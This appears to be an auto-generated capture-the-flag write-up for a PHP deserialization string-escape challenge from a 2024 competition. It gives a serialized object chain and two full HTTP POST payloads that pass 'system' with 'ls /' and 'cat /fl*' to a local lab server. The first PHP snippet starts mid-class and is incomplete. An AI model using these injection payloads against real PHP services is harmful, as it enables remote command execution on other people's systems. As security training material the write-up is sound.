# 天山固网2024 字符串逃逸

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-143935DD89AD0274`
> Repository: ProbiusOfficial/PHPSerialize-labs
> Original path: exerciseCollection/天山固网2024-字符串逃逸/readme.md
> Source: https://github.com/ProbiusOfficial/PHPSerialize-labs/blob/6bd9dbb82b45dc128626107977d7b4bbbf5ce06d/exerciseCollection/天山固网2024-字符串逃逸/readme.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

字符串逃逸反序列化，call_user_func没有对任何函数进行过滤，传入system执行任意命令即可 搜flag 读flag

## Concept

字符串逃逸反序列化，call_user_func没有对任何函数进行过滤，传入system执行任意命令即可 搜flag 读flag

## Objective

Reproduce the documented solution for 天山固网2024 字符串逃逸 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
test1 = "system";
        $this->test2 = "cat /fl*";
    }
}
class C1 {
    public $test1;
    
    public function __construct() {
        $this->test1 = new D1();
    }
}
// echo serialize(new C1());
$c = new C1();
$a = array(11,$c);
echo serialize($a);

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
POST /index.php HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 223

a=fakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakes&b=;s:5:"test2";a:2:{i:0;i:12;i:0;O:2:"C1":1:{s:5:"test1";O:2:"D1":2:{s:5:"test1";s:6:"system";s:5:"test2";s:4:"ls /";}}}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
POST /index.php HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 227

a=fakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakesfakes&b=;s:5:"test2";a:2:{i:0;i:12;i:1;O:2:"C1":1:{s:5:"test1";O:2:"D1":2:{s:5:"test1";s:6:"system";s:5:"test2";s:8:"cat /fl*";}}}

## Source

- Repository: `ProbiusOfficial/PHPSerialize-labs`
- Path: `exerciseCollection/天山固网2024-字符串逃逸/readme.md`
- Commit: `6bd9dbb82b45dc128626107977d7b4bbbf5ce06d`
- URL: https://github.com/ProbiusOfficial/PHPSerialize-labs/blob/6bd9dbb82b45dc128626107977d7b4bbbf5ce06d/exerciseCollection/天山固网2024-字符串逃逸/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
